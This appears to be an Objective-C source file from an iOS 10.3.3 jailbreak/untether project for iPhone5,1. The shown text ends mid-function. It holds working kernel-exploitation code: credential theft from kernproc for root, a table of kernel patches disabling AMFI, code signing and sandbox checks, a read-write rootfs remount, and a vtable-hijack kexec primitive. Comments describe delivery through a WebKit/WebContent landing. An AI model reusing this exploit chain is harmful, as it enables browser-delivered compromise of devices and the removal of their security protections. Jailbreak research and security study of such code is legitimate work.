#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <sys/stat.h>
#import <spawn.h>
#import <sys/wait.h>
#import <sys/mount.h>
#import <string.h>
#import <stdlib.h>
#import <CommonCrypto/CommonDigest.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <sys/select.h>
#include <dirent.h>
#include <spawn.h>
#include <netdb.h>
#include <sys/sysctl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#import "v0rtex.h"
#import "offsets.h"

extern char **environ;
#define TESSERA_ONE_FILE 0
/* Semi-untether milestone (the build we are validating): session-rw mount,
   no journal commits, no kexec/writer, no reboot on success.  Every
   "#if TESSERA_SEMI" below depends on this define; it was lost in a payload
   rewrite, which silently turned the last runs into the full untether path. */
#ifndef TESSERA_SEMI
#define TESSERA_SEMI 1
#endif
/* Journal probe build: keep the journal attached, do one tiny journaled
   write on the clean volume, log the journal state, reboot.  Proves whether
   report 156's end_transaction failure is the journal itself or was measured
   on an already-corrupt volume. */
#ifndef TESSERA_JPROBE
#define TESSERA_JPROBE 1
#endif
/* Userland-only IOKit provider-chain probe: needs no tfp0 and no kernel
   exploit at all.  The WebKit landing loads this dylib; the entry then only
   walks IOMedia / IOService parents and logs classes and registry
   properties, so it answers whether LwVM is in the rootfs path and what the
   registry thinks the write state is, without touching the kernel. */
#ifndef TESSERA_IOPROBE
#define TESSERA_IOPROBE 0
#endif
#ifndef TESSERA_CHAINPROBE
#define TESSERA_CHAINPROBE 0
#endif
#ifndef TESSERA_TEXTPATCH
#define TESSERA_TEXTPATCH 0
#endif
#ifndef TESSERA_LWVMFIX
#define TESSERA_LWVMFIX 1
#endif
#ifndef TESSERA_NOMOUNT
#define TESSERA_NOMOUNT 1
#endif
#ifndef TESSERA_JDIAG
#define TESSERA_JDIAG 0
#endif
#ifndef TESSERA_UNTETHER
#define TESSERA_UNTETHER 0
#endif
#ifndef TESSERA_SITE
#define TESSERA_SITE 1
#endif
#ifndef TESSERA_PROBE
#define TESSERA_PROBE 0
#endif
#ifndef TESSERA_PATCHCHECK
#define TESSERA_PATCHCHECK 0
#endif
#ifndef TESSERA_READCHECK
#define TESSERA_READCHECK 0
#endif
#ifndef TESSERA_STATECHECK
#define TESSERA_STATECHECK 0
#endif
#ifndef TESSERA_EXECCHECK
#define TESSERA_EXECCHECK 0
#endif
#ifndef TESSERA_EXEC2
#define TESSERA_EXEC2 0
#endif
#ifndef TESSERA_BOOTSTRAP
#define TESSERA_BOOTSTRAP 0
#endif
#ifndef TESSERA_BOOTSTRAP2
#define TESSERA_BOOTSTRAP2 0
#endif
#ifndef TESSERA_BOOTSTRAP3
#define TESSERA_BOOTSTRAP3 0
#endif
#ifndef TESSERA_PREFLIGHT
#define TESSERA_PREFLIGHT 0
#endif
#ifndef TESSERA_POSTCHECK
#define TESSERA_POSTCHECK 0
#endif
#ifndef TESSERA_ICONCHK
#define TESSERA_ICONCHK 0
#endif
#ifndef TESSERA_ICONFIX
#define TESSERA_ICONFIX 0
#endif
#ifndef TESSERA_ICONREG
#define TESSERA_ICONREG 0
#endif
static int kvread32(task_t, kptr_t, uint32_t *);
static int kvwrite32(task_t, kptr_t, uint32_t);
mach_port_t g_tfp0 = MACH_PORT_NULL;
uint32_t g_my_ucred = 0;
uint32_t g_kernproc = 0;
int tf_kvread32(mach_port_t tp, uint32_t va, uint32_t *out) { return kvread32(tp, va, out); }
int tf_kvwrite32(mach_port_t tp, uint32_t va, uint32_t v) { return kvwrite32(tp, va, v); }
static void tf_mlog(const char *line);
extern mach_port_t sock_port_get_tfp0(kptr_t *);
extern void init_kernel_memory(mach_port_t);
extern uintptr_t find_port(mach_port_name_t port, kptr_t task_self);
extern uintptr_t task_self_addr(void);
extern size_t kread(kptr_t where, void *p, size_t size);
extern size_t kwrite(kptr_t where, const void *p, size_t size);
extern uintptr_t kread_uintptr(kptr_t where);
extern size_t kwrite_uintptr(kptr_t where, uintptr_t v);
extern size_t kwrite_uint32(kptr_t where, uint32_t v);
extern kptr_t kmem_alloc(uint64_t size);
extern kern_return_t IOServiceOpen(mach_port_t service, mach_port_t owning, uint32_t type, mach_port_t *client);
extern mach_port_t IOServiceGetMatchingService(mach_port_t master, void *matching);
extern void *IOServiceMatching(const char *name);
extern kern_return_t IOObjectRelease(mach_port_t object);
extern kern_return_t IOConnectTrap6(mach_port_t connect, uint32_t index,
                                    uintptr_t p1, uintptr_t p2, uintptr_t p3,
                                    uintptr_t p4, uintptr_t p5, uintptr_t p6);
extern const mach_port_t kIOMasterPortDefault;
/* IOKit registry + CoreFoundation, declared by hand: this payload links with
   -undefined dynamic_lookup, so the symbols resolve from the loaded
   frameworks.  CFString values are built at runtime instead of CFSTR(): the
   images are JIT-loaded by our own loader, and static __cfstring constants
   would need __DATA binding we do not perform. */
typedef mach_port_t io_object_t;
typedef io_object_t io_iterator_t;
typedef io_object_t io_service_t;
extern kern_return_t IOServiceGetMatchingServices(mach_port_t master, void *matching,
                                                  io_iterator_t *existing);
extern io_object_t IOIteratorNext(io_iterator_t iterator);
extern kern_return_t IOObjectGetClass(io_object_t object, char *className);
extern kern_return_t IORegistryEntryGetName(io_object_t entry, char *name);
extern kern_return_t IORegistryEntryGetParentEntry(io_object_t entry, const char *plane, io_object_t *parent);
/* CoreFoundation is already declared by Foundation.framework; only the IOKit
   registry accessors are missing here. */
extern CFTypeRef IORegistryEntryCreateCFProperty(io_object_t entry, CFStringRef key,
                                                 CFAllocatorRef alloc, uint32_t options);
extern kern_return_t IORegistryEntryCreateCFProperties(io_object_t entry,
                                                 CFMutableDictionaryRef *properties,
                                                 CFAllocatorRef alloc, uint32_t options);
#define TESSERA_CFUTF8 kCFStringEncodingUTF8
extern int disconnectx(int, uint32_t, uint32_t);
extern int reboot(int);
extern kptr_t v0rtex_kcall(kptr_t,kptr_t,kptr_t,kptr_t,kptr_t,kptr_t,kptr_t,kptr_t);
extern int g_untar_errors;
extern int g_untar_skip_var;
extern int g_untar_skip_danger;
extern int g_untar_only_danger;
extern int g_untar_skip_boot_links;
extern int g_untar_only_boot_links;
extern int g_untar_fsync_errors;
extern kptr_t g_v0_self_proc;
extern int extract_tgz(const char *archive, const char *dst);
extern kern_return_t mach_vm_read_overwrite(vm_map_t, mach_vm_address_t, mach_vm_size_t, mach_vm_address_t, mach_vm_size_t*);
extern kern_return_t mach_vm_protect(vm_map_t, mach_vm_address_t, mach_vm_size_t, boolean_t, vm_prot_t);
extern kern_return_t mach_vm_write(vm_map_t, mach_vm_address_t, vm_offset_t, mach_msg_type_number_t);

struct item { const char *name; const char *sha256; };
static struct item items[] = {
    { "apt7-lib_0.7.25.3-14_iphoneos-arm.deb",    "b8aaa55d81cce0e30efdcc044d375d583d6294123c99266c89db7a54e37f1ef7" },
    { "apt7-key_0.7.25.3-3_iphoneos-arm.deb",     "5f96dcc9778aea3d5f0a02a035f14426d257c2ffe328984c8226b48ae03b77ff" },
    { "berkeleydb_4.6.21-5_iphoneos-arm.deb",     "6754bcc64405a837c900040420838378d81e9e1df8ea70ae50ed4f91a33d8971" },
    { "apt7_0.7.25.3-9_iphoneos-arm.deb",         "09e9b0dba087ee93385b8591f3d2e0005d78187e95d8633525fd92cf045f69ab" },
    { "com.breakfast.app_1.1.0_iphoneos-arm.deb", "a5c59216c997290d17bbb596525e14694a7b6aef8e3c7d7f25e105191c291f5f" },
    { "gnupg_1.4.8-4_iphoneos-arm.deb", "9ead71f65ad62e95b31cc821dd6e7b6a3dbd930a7a49e96f280a2988288f5187" },
    { "uikittools_1.1.12_iphoneos-arm.deb", "6c8d484763f0fd83c70d9bd660d2a0daca6175b6898a624a3ca256f08d9399e0" },
    { "com.staturnz.procyon_1.0_iphoneos-arm.deb", "a186d1499a1ef1d04503795922a2e041ab35f67b51f625c9bd47c93d8bcd2614" },
    { "__procyon.tar", "88e9e555c356c1e0e6d8ba275adfc23c3ca76203db4b8fb708099a4f0fb8fa62" },
};
#define NITEMS (sizeof(items)/sizeof(items[0]))

static unsigned char *g_data;
static unsigned g_len;

static const char *STAGE0_NAME = "__stage0.tar";
static const char *PROCYON_NAME = "__procyon.tar";
static const char *PROCYON_SHA = "88e9e555c356c1e0e6d8ba275adfc23c3ca76203db4b8fb708099a4f0fb8fa62";
static const char *STAGE0_SHA = "77c94f1b56ddfa19b5f575dce196e2b83fc3aff10e9f697b8ffd3740c02f46ca";
static const char *sha_for(const char *name, size_t n)
{
    if (strlen(STAGE0_NAME) == n && memcmp(STAGE0_NAME, name, n) == 0) return STAGE0_SHA;
    if (strlen(PROCYON_NAME) == n && memcmp(PROCYON_NAME, name, n) == 0) return PROCYON_SHA;
    for (unsigned i = 0; i < NITEMS; i++)
        if (strlen(items[i].name) == n && memcmp(items[i].name, name, n) == 0)
            return items[i].sha256;
    return NULL;
}

static int sha256_ok(const unsigned char *p, size_t n, const char *hex)
{
    unsigned char d[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(p, (CC_LONG)n, d);
    char got[CC_SHA256_DIGEST_LENGTH * 2 + 1];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) sprintf(got + i * 2, "%02x", d[i]);
    return strcmp(got, hex) == 0;
}

/* Hash staged files incrementally so the large bootstrap archives never need
   to be mapped into WebContent (or copied into its JavaScript payload blob). */
static int sha256_file_ok(const char *path, const char *hex, off_t *size_out)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -errno;

    CC_SHA256_CTX ctx;
    CC_SHA256_Init(&ctx);
    unsigned char buf[16384];
    off_t total = 0;
    for (;;) {
        ssize_t n = read(fd, buf, sizeof buf);
        if (n < 0) {
            if (errno == EINTR) continue;
            int e = -errno;
            close(fd);
            return e;
        }
        if (n == 0) break;
        CC_SHA256_Update(&ctx, buf, (CC_LONG)n);
        total += (off_t)n;
    }
    if (close(fd) != 0) return -errno;

    unsigned char d[CC_SHA256_DIGEST_LENGTH];
    char got[CC_SHA256_DIGEST_LENGTH * 2 + 1];
    CC_SHA256_Final(d, &ctx);
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++)
        sprintf(got + i * 2, "%02x", d[i]);
    if (size_out) *size_out = total;
    return strcmp(got, hex) == 0;
}

static int write_all(const char *path, const unsigned char *p, size_t n)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) return -errno;
    size_t off = 0;
    while (off < n) {
        ssize_t w = write(fd, p + off, n - off);
        if (w <= 0) { int e = -errno; close(fd); return e; }
        off += (size_t)w;
    }
    if (fsync(fd) != 0) { int e = -errno; close(fd); return e; }
    if (close(fd) != 0) return -errno;
    return 0;
}

static int run(char *const argv[], const char *logpath)
{
    posix_spawn_file_actions_t fa;
    posix_spawn_file_actions_init(&fa);
    if (logpath) {
        posix_spawn_file_actions_addopen(&fa, 1, logpath, O_CREAT | O_WRONLY | O_APPEND, 0644);
        posix_spawn_file_actions_addopen(&fa, 2, logpath, O_CREAT | O_WRONLY | O_APPEND, 0644);
    }
    pid_t pid = 0;
    int rc = posix_spawn(&pid, argv[0], &fa, NULL, argv, environ);
    posix_spawn_file_actions_destroy(&fa);
    if (rc != 0) return -rc;
    int st = 0;
    if (waitpid(pid, &st, 0) < 0) return -errno;
    return WIFEXITED(st) ? WEXITSTATUS(st) : 128 + WTERMSIG(st);
}

static uint32_t le32(const unsigned char *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}


/* --- procyon-compatible kernel patches (iPhone5,1 / 10.3.3) -------------
   Offsets below are procyon's patch table for this exact kernel build
   (xnu-3789.70.16~4, S5L8950X).  They are physical addresses based at
   KERNEL_PHYS_BASE; the kernel is mapped at KERNEL_PHYS_BASE + slide. */
#define KERNEL_PHYS_BASE 0x80001000u
#define P_MOUNT_PATCH 0x801030e2u
#define P_PROC_ENFORCE 0x803fe20cu
#define P_ICHD1 0x80391428u
#define P_ICHD2 0x80437ea0u

static uint32_t kslide_of(kptr_t kbase) { return (uint32_t)(kbase - KERNEL_PHYS_BASE); }
static uint32_t kva_of(kptr_t kbase, uint32_t pa) { return pa + kslide_of(kbase); }

static int kread32(task_t tfp0, kptr_t kbase, uint32_t pa, uint32_t *out)
{
    mach_vm_size_t got = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)kva_of(kbase, pa), 4,
                                              (mach_vm_address_t)out, &got);
    return (kr == KERN_SUCCESS && got == 4) ? 0 : -1;
}

static int kwrite_buf(task_t tfp0, kptr_t kbase, uint32_t pa, const void *buf, unsigned n)
{
    kern_return_t kr = mach_vm_write(tfp0, (mach_vm_address_t)kva_of(kbase, pa),
                                     (vm_offset_t)buf, (mach_msg_type_number_t)n);
    return kr == KERN_SUCCESS ? 0 : -1;
}

static int kwrite8(task_t tfp0, kptr_t kbase, uint32_t pa, uint8_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 1); }
static int kwrite16(task_t tfp0, kptr_t kbase, uint32_t pa, uint16_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 2); }
static int kwrite32(task_t tfp0, kptr_t kbase, uint32_t pa, uint32_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 4); }

/* Runtime kernel VA (already slid) read/write, for data (writable) pages. */
static int kvread32(task_t tfp0, kptr_t va, uint32_t *out)
{
    mach_vm_size_t got = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)va, 4,
                                              (mach_vm_address_t)out, &got);
    return (kr == KERN_SUCCESS && got == 4) ? 0 : -1;
}
static int kvwrite32(task_t tfp0, kptr_t va, uint32_t v)
{
    kern_return_t kr = mach_vm_write(tfp0, (mach_vm_address_t)va, (vm_offset_t)&v, 4);
    return kr == KERN_SUCCESS ? 0 : -1;
}

/* Root mount via our own proc: open("/") -> filedesc -> vnode -> v_mount.
   Offsets from procyon's table for this kernel.  v_mount is vnode+0x84 and
   mnt_flag is mount+0x38 (matches the mount(2) check). */
static kptr_t root_vnode_mount(task_t tfp0, kptr_t *vnode_out)
{
    if (vnode_out) *vnode_out = 0;
    if (!g_v0_self_proc) return 0;
    chdir("/");
    int fd = open("/", O_RDONLY);
    if (fd < 0) return 0;
    uint32_t p_fd = 0, ofiles = 0, fproc = 0, fglob = 0, vnode = 0, vmount = 0;
    int ok = kvread32(tfp0, g_v0_self_proc + 0x9c, &p_fd) == 0 && p_fd &&
             kvread32(tfp0, p_fd + 0x0, &ofiles) == 0 && ofiles &&
             kvread32(tfp0, ofiles + (uint32_t)fd * 4, &fproc) == 0 && fproc &&
             kvread32(tfp0, fproc + 0x8, &fglob) == 0 && fglob &&
             kvread32(tfp0, fglob + 0x28, &vnode) == 0 && vnode &&
             kvread32(tfp0, vnode + 0x84, &vmount) == 0 && vmount;
    close(fd);
    if (!ok) return 0;
    if (vnode_out) *vnode_out = vnode;
    return (kptr_t)vmount;
}

#define MNT_ROOTFS_FLAG 0x4000u


static int patch_mount(task_t tfp0, kptr_t kbase)
{
    char l[160];
    uint32_t before = 0, after = 0;
    kread32(tfp0, kbase, P_MOUNT_PATCH, &before);
    int r = kwrite8(tfp0, kbase, P_MOUNT_PATCH + 1, 0xe0);
    kread32(tfp0, kbase, P_MOUNT_PATCH, &after);
    NSLog(@"TESSERA-MOUNTPATCH w=%d before=0x%08x after=0x%08x", r, (unsigned)before, (unsigned)after);
    snprintf(l, sizeof l, "mount patch: write=%d before=0x%08x after=0x%08x",
             r, before, after);
    tf_mlog(l);
    return (r == 0 && ((after >> 8) & 0xffu) == 0xe0u) ? 0 : -1;
}


/* AMFI / cs enforcement patches, same bytes procyon applies at boot. */
#define P_MAPFORIO 0x80cca184u
#define P_PID_CHECK 0x802d8cd4u
#define P_LOCKED_TASK 0x8002a90cu
#define P_SBCALL_DBG 0x80fc2ff4u
#define P_SB_DISABLE 0x80fc28dau
#define P_KCONF_STUB 0x80cd204cu
#define P_RET1_GADGET 0x80016c1fu
#define P_CS_REQUIRE_LV 0x8025f646u
#define P_CSOPS 0x8027f29au
#define P_AMFI_CSFLAGS 0x807ea066u
#define P_AMFI_CRED 0x807ea040u
#define P_AMFI_VNODE_SIG 0x807eaf8cu
#define P_AMFI_ENT 0x807e9a98u
#define P_AMFI_VNODE_EXEC 0x807eb3ccu

static int knop16(task_t tfp0, kptr_t kbase, uint32_t pa, unsigned count)
{
    int bad = 0;
    for (unsigned i = 0; i < count; i++)
        if (kwrite16(tfp0, kbase, pa + i * 2, 0xbf00) != 0) bad++;
    return bad;
}

static int apply_amfi_patches(task_t tfp0, kptr_t kbase)
{
    uint32_t enforce = 0;
    (void)kread32(tfp0, kbase, P_PROC_ENFORCE, &enforce);
    /* Reapply the complete idempotent patch set even when proc_enforce is
       already zero.  A prior interrupted run may have written that first
       word but not the later AMFI/csops sites. */
    static const unsigned char csflags_blob[18] = {
        0x21, 0xf4, 0x7c, 0x51, 0x20, 0x46, 0x41, 0xf0, 0x80,
        0x61, 0x41, 0xf0, 0x0f, 0x01, 0xca, 0xf8, 0x00, 0x10
    };
    int bad = 0;

    bad += kwrite32(tfp0, kbase, P_PROC_ENFORCE, 0) != 0;
    bad += kwrite32(tfp0, kbase, P_ICHD1, 1) != 0;
    bad += kwrite32(tfp0, kbase, P_ICHD2, 1) != 0;
    bad += kwrite32(tfp0, kbase, 0x800844e2u, 0x0b01f04fu) != 0;   /* vm_fault_enter */
    bad += kwrite32(tfp0, kbase, 0x8008b8ecu, 0xbf00bf00u) != 0;   /* vm_map_enter */
    bad += kwrite32(tfp0, kbase, 0x8009199cu, 0xbf00bf00u) != 0;   /* vm_map_protect */
    bad += kwrite16(tfp0, kbase, P_CS_REQUIRE_LV, 0x2000) != 0;
    bad += kwrite32(tfp0, kbase, P_CSOPS, 0xbf00bf00u) != 0;
    bad += kwrite16(tfp0, kbase, P_CSOPS + 4, 0xbf00) != 0;
    bad += kwrite8(tfp0, kbase, P_MOUNT_PATCH + 1, 0xe0) != 0;
    bad += kwrite32(tfp0, kbase, P_MAPFORIO, 0xbf002000u) != 0;
    bad += kwrite32(tfp0, kbase, P_MAPFORIO + 4, 0xbf00bf00u) != 0;
    bad += kwrite32(tfp0, kbase, P_KCONF_STUB, P_RET1_GADGET + kslide_of(kbase)) != 0;
    bad += kwrite32(tfp0, kbase, P_SBCALL_DBG, 0xbf00bf00u) != 0;
    bad += kwrite16(tfp0, kbase, P_PID_CHECK, 0xbf00) != 0;
    bad += kwrite16(tfp0, kbase, P_SB_DISABLE, 0xbf00) != 0;
    bad += kwrite8(tfp0, kbase, P_LOCKED_TASK + 1, 0xe0) != 0;

    bad += kwrite_buf(tfp0, kbase, P_AMFI_CSFLAGS, csflags_blob, sizeof csflags_blob) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_CRED, 2);
    bad += kwrite8(tfp0, kbase, P_AMFI_CRED + 5, 0xe0) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_VNODE_SIG, 10);
    bad += knop16(tfp0, kbase, P_AMFI_ENT, 3);
    bad += kwrite16(tfp0, kbase, P_AMFI_ENT + 6, 0x2001) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_VNODE_EXEC, 6);

    uint32_t a = 0, b = 0;
    kread32(tfp0, kbase, P_AMFI_VNODE_EXEC, &a);
    kread32(tfp0, kbase, P_CSOPS, &b);
    NSLog(@"TESSERA-AMFI bad=%d enforce0=0x%08x exec=0x%08x csops=0x%08x slide=0x%x",
          bad, (unsigned)enforce, (unsigned)a, (unsigned)b,
          (unsigned)kslide_of(kbase));
    return bad;
}

static int remount_rootfs_rw(int force)
{
    struct statfs fs;
    if (statfs("/", &fs) != 0) return -errno;
    if (!force && !(fs.f_flags & MNT_RDONLY)) return 0;
    /* hfs MNT_UPDATE takes a char ** to the device path, not a statfs.
       Passing the statfs returns EFAULT (observed as rw=-14). */
    const char *dev = "/dev/disk0s1s1";
    if (mount("hfs", "/", MNT_UPDATE, &dev) != 0) {
        int e = errno;
        NSLog(@"RM update failed errno=%d dev=%s", e, dev);
        return -e;
    }
    struct statfs after;
    if (statfs("/", &after) == 0) {
        NSLog(@"RM after flags=0x%x ro=%d", after.f_flags, !!(after.f_flags & MNT_RDONLY));
        if (after.f_flags & MNT_RDONLY) return -30;   /* EROFS */
    }
    return 0;
}


/* Stock stage 1 on sock_port: root -> rootfs writable (mount data flags)
   -> extract procyon -> reboot.  No v0rtex, no mount(2). */
/* ---- Tessera phased install --------------------------------------------
   Phase 1 (rootfs half survives?): extract everything except procyon's
   SpringBoard-disable plist.  Nothing here can take the UI down, so the
   next boot either shows the untether working (loader symlink is live) or
   a normal phone.
   Phase 2: the rootfs half is still present after a boot, so arm the
   untether (plist) and drop a rescue daemon that brings SpringBoard back
   if the boot chain does not finish.                                        */

static void tf_put(int fd, const char *p, size_t n)
{
    size_t off = 0;
    while (off < n) { ssize_t w = write(fd, p + off, n - off); if (w <= 0) break; off += (size_t)w; }
}

static void tf_write(char *path, const char *body, int len, int mode)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, mode);
    if (fd < 0) { NSLog(@"TESSERA-WRITE open %s: %d", path, errno); return; }
    tf_put(fd, body, (size_t)len);
    if (fsync(fd) != 0) NSLog(@"TESSERA-WRITE fsync %s: %d", path, errno);
    fchmod(fd, mode);
    close(fd);
    NSLog(@"TESSERA-WRITE %s len=%d", path, len);
}

extern void syslog(int pri, const char *fmt, ...);

/* Reliable diagnostic channel: the page itself talks to a Mac on the LAN
   (same origin, so the WebContent sandbox allows it).  Sending each TESS
   line as a GET lands it in the Mac's httpd log immediately, independent of
   the USB syslog stream, and survives a panic/reboot. */
static int g_netlog_on;
static void tf_netlog_raw(const char *line)
{
    /* UDP: no handshake, no listen backlog, no blocking.  The exploit
       already uses UDP sockets in WebContent, and datagrams still leave the
       device while the kernel is dying, so the Mac keeps the record even if
       the next jprobe step panics. */
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_len = sizeof sa;
    sa.sin_family = AF_INET;
    sa.sin_port = htons(9999);
    sa.sin_addr.s_addr = htonl(0xC0A80801u);   /* 192.168.8.1, override for your lab */
    (void)sendto(fd, line, strlen(line), 0, (struct sockaddr *)&sa, sizeof sa);
    close(fd);
}

static void tf_netlog(const char *line)
{
    if (!g_netlog_on) return;
    tf_netlog_raw(line);
}

static void tf_mlog(const char *line)
{
    /* syslog is the reliable channel: the file below can become unwritable
       (root-owned / sandboxed) and then every stage goes silent. */
    syslog(3, "TESS %s", line);
    tf_netlog(line);
    /* the old path is root-owned and no longer writable from the payload;
       fall back to files mobile can create */
    static const char *paths[] = {
        "/var/mobile/Media/tessera.log",
        "/var/mobile/Media/tl2.log",
        "/var/mobile/Media/tl3.log",
        "/var/mobile/Media/tessera-mobile.log",
    };
    /* Pin the first writable file for this process.  Otherwise the early
       pre-root lines can land in tl2.log and later root lines in tessera.log,
       splitting the only record of a scarce landing. */
    static int chosen = -1;
    unsigned begin = chosen >= 0 ? (unsigned)chosen : 0;
    unsigned end = chosen >= 0 ? begin + 1 : (unsigned)(sizeof paths / sizeof paths[0]);
    for (unsigned pi = begin; pi < end; pi++) {
        int fd = open(paths[pi], O_CREAT | O_WRONLY | O_APPEND, 0666);
        if (fd < 0) continue;
        if (chosen < 0) chosen = (int)pi;
        tf_put(fd, line, strlen(line));
        tf_put(fd, "\n", 1);
        fsync(fd);
        close(fd);
        return;
    }
}

static mach_port_t tf_root(uint32_t *kb_out, uint32_t *mp_out)
{
    char l[320];
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    snprintf(l, sizeof l,
             "root exploit: tp=0x%x kb=0x%x selfproc=0x%x pid=%d uid=%d euid=%d",
             (unsigned)tp, (unsigned)kb, (unsigned)g_v0_self_proc, getpid(),
             getuid(), geteuid());
    tf_mlog(l);
    if (tp == MACH_PORT_NULL || kb < KERNEL_PHYS_BASE) return MACH_PORT_NULL;
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    int rkt = kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t direct_pid = 0;
    int rdirect = -1;
    if (g_v0_self_proc >= 0x80000000u) {
        rdirect = kvread32(tp, g_v0_self_proc + 0x8, &direct_pid);
        if (rdirect == 0 && direct_pid == (uint32_t)getpid())
            myproc = (uint32_t)g_v0_self_proc;
    }
    int walked = 0;
    if (!myproc) {
        uint32_t t = ktask;
        int mypid = getpid();
        for (walked = 0; walked < 2000 && t; walked++) {
            uint32_t next = 0, bsd = 0, pid = 0;
            if (kvread32(tp, t + 0x18, &next) != 0) break;
            if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
                kvread32(tp, bsd + 0x8, &pid) == 0 &&
                pid == (uint32_t)mypid) {
                mytask = t;
                myproc = bsd;
                break;
            }
            t = next;
            if (t == ktask) break;
        }
    }
    if (myproc && g_v0_self_proc != myproc) g_v0_self_proc = myproc;
    int rkp = ktask ? kvread32(tp, ktask + 0x22c, &kproc) : -1;
    int rkc = kproc ? kvread32(tp, kproc + 0x98, &kcred) : -1;
    uint32_t oldcred = 0, newcred = 0;
    int roc = myproc ? kvread32(tp, myproc + 0x98, &oldcred) : -1;
    int rwc = (myproc && kcred) ? kvwrite32(tp, myproc + 0x98, kcred) : -1;
    int rnc = myproc ? kvread32(tp, myproc + 0x98, &newcred) : -1;
    errno = 0;
    int rgid = (rwc == 0 && newcred == kcred) ? setgid(0) : -1;
    int egid = errno;
    errno = 0;
    int ruid = (rwc == 0 && newcred == kcred) ? setuid(0) : -1;
    int euid = errno;
    snprintf(l, sizeof l,
             "root creds: rkt=%d ktask=0x%x direct_r=%d direct_pid=%u mytask=0x%x myproc=0x%x walked=%d rkp=%d kproc=0x%x rkc=%d kcred=0x%x old=0x%x write=%d readback=%d new=0x%x setgid=%d/%d setuid=%d/%d uid=%d euid=%d",
             rkt, ktask, rdirect, direct_pid, mytask, myproc, walked, rkp,
             kproc, rkc, kcred, oldcred, rwc, rnc, newcred, rgid, egid,
             ruid, euid, getuid(), geteuid());
    tf_mlog(l);
    g_tfp0 = tp; g_my_ucred = kcred; g_kernproc = kproc;
    uint32_t vn = 0, mp = 0, global_mp = 0, fdmp = 0, mf = 0, mk = 0;
    kptr_t fdvn = 0;
    int rvn = kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    int rmp = vn ? kvread32(tp, vn + 0x84, &mp) : -1;
    global_mp = mp;
    if (myproc) {
        fdmp = (uint32_t)root_vnode_mount(tp, &fdvn);
        if (!mp && fdmp) mp = fdmp;
    }
    int rmf = mp ? kvread32(tp, mp + 0x38, &mf) : -1;
    int rmk = mp ? kvread32(tp, mp + 0x3c, &mk) : -1;
    snprintf(l, sizeof l,
             "root mount: rvn=%d rootvnode=0x%x rmp=%d global_mp=0x%x fdvnode=0x%x fd_mp=0x%x chosen=0x%x rmf=%d mf=0x%08x rmk=%d mk=0x%08x",
             rvn, vn, rmp, global_mp, (uint32_t)fdvn, fdmp, mp, rmf, mf,
             rmk, mk);
    tf_mlog(l);
    if (kb_out) *kb_out = (uint32_t)kb;
    if (mp_out) *mp_out = mp;
    errno = 0;
    return tp;
}

static const char *tf_rescue_sh =
"#!/bin/sh\n"
"exec >>/var/mobile/Media/tessera-boot.log 2>&1\n"
"echo \"=== tessera rescue boot\"\n"
"/bin/date\n"
"/bin/ls -l /usr/libexec/wifiFirmwareLoaderLegacy /usr/sbin/racoon /etc/racoon/racoon.conf /etc/racoon/stage2 /var/root/procyon/stage3.bin /usr/bin/procyon\n"
"/bin/cat /var/db/com.apple.xpc.launchd/disabled.plist\n"
"/bin/launchctl list | /usr/bin/grep -iE 'racoon|firmware|SpringBoard|backboard'\n"
"/bin/sleep 20\n"
"/bin/launchctl enable system/com.apple.backboardd\n"
"/bin/launchctl enable system/com.apple.SpringBoard\n"
"/bin/launchctl start system/com.apple.backboardd\n"
"/bin/launchctl start system/com.apple.SpringBoard\n"
"echo \"=== tessera rescue done\"\n";

static const char *tf_rescue_plist =
"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
"<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
"<plist version=\"1.0\">\n<dict>\n"
"<key>Label</key><string>com.tessera.rescue</string>\n"
"<key>ProgramArguments</key><array><string>/bin/sh</string><string>/var/root/tessera-rescue.sh</string></array>\n"
"<key>RunAtLoad</key><true/>\n"
"<key>KeepAlive</key><false/>\n"
"</dict>\n</plist>\n";

/* ---------------- kexec via a real IOSurfaceRootUserClient ----------------
   sockH3lix kutil.m ported to the sock_port tfp0 flow (32-bit).  We keep the
   real connection port and only swap its ip_kobject to a copy of the user
   client whose vtable is a copy with slot 0xE1 (IOUserClient::
   getExternalTrapForIndex) redirected to `ldr r0,[r0,#0xc]; bx lr`
   (static 0x802D1D45).  The trap then returns *(fake+0xC) = fake+0x100 as the
   IOExternalTrap*, which is why the {object, func, adjust} triple lives there.
   Every call must stay inside this process while the connection is open. */
#define KX_SLOT_TRAP   0xE1u        /* vtable slot, offset 0x384 */
#define KX_GADGET_LDR  0x802D1D45u  /* ldr r0,[r0,#0xc]; bx lr (static VA) */
#define KX_IP_KOBJECT  0x48u        /* kport_t.ip_kobject, 10.x 32-bit */

static mach_port_t g_kx_uc;
static uint32_t g_kx_port_kaddr, g_kx_real_obj, g_kx_fake_obj, g_kx_fake_vtab;
static int g_kx_state;              /* 1 = ready */

static int kx_init(mach_port_t tp, uint32_t kb)
{
